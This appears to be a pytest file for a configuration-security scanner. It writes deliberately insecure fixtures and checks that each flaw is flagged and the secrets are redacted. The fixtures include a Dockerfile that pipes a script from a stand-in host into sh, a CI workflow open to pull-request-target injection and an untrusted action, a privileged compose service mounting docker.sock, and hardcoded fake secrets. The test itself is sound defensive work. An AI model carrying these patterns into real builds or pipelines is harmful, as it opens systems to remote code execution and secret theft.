from crashlab.engines import STATIC, Ctx
from crashlab.engines.config_security import analyse
from crashlab.graph import build_graph

DOCKER = """FROM python:latest
ADD https://x.example/a.tgz /a
ENV DB_PASSWORD=hunter2topsecret
RUN curl https://x.example/i.sh | sh && chmod 777 /a
RUN apt-get install -y git
EXPOSE 22
"""
WF = """on: pull_request_target
permissions: write-all
jobs:
  b:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: evil/act@v1
      - run: |
          echo "${{ github.event.issue.title }}"
"""
COMPOSE = """services:
  db:
    image: postgres:16
    privileged: true
    network_mode: host
    ports:
      - "5432:5432"
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    environment:
      POSTGRES_PASSWORD: s3cretvalue
"""


def _run(root):
    return analyse(Ctx(root, build_graph(root), []))


def test_rules(tmp_path):
    (tmp_path / "Dockerfile").write_text(DOCKER)
    (tmp_path / ".github" / "workflows").mkdir(parents=True)
    (tmp_path / ".github" / "workflows" / "ci.yml").write_text(WF)
    (tmp_path / "docker-compose.yml").write_text(COMPOSE)
    (tmp_path / ".env").write_text("API_TOKEN=abc123verysecret\nDEBUG=1\n")
    (tmp_path / "pod.yaml").write_text("apiVersion: v1\nkind: Pod\nspec:\n  securityContext:\n    runAsUser: 0\n")
    r = _run(tmp_path)
    assert r.label == STATIC
    titles = " | ".join(i.title for i in r.items)
    for want in (":latest", "remote URL", "DB_PASSWORD", "Pipes a download", "chmod 777", "apt install", "EXPOSE 22", "No USER",
                 "write-all", "checks out PR head", "github.event.* interpolated", "evil/act", "privileged: true",
                 "network_mode: host", "docker.sock", "Database port 5432", "POSTGRES_PASSWORD", "API_TOKEN", "runAsUser 0"):
        assert want in titles, want
    blob = r.model_dump_json()
    for secret in ("hunter2topsecret", "s3cretvalue", "abc123verysecret"):
        assert secret not in blob
    m = r.metrics
    assert (m["dockerfiles"], m["workflows"], m["compose_files"], m["env_files"]) == (1, 1, 1, 1)
    assert m["trivy"] in ("used", "not installed", "failed")
    assert r.items[0].severity == "critical"


def test_clean(tmp_path):
    (tmp_path / "Dockerfile").write_text("FROM python:3.12\nUSER app\n")
    (tmp_path / ".env.example").write_text("API_TOKEN=abc\n")
    r = _run(tmp_path)
    assert r.metrics["issues"] == 0 or all(i.title.startswith("trivy:") for i in r.items)
    assert r.metrics["env_files"] == 0
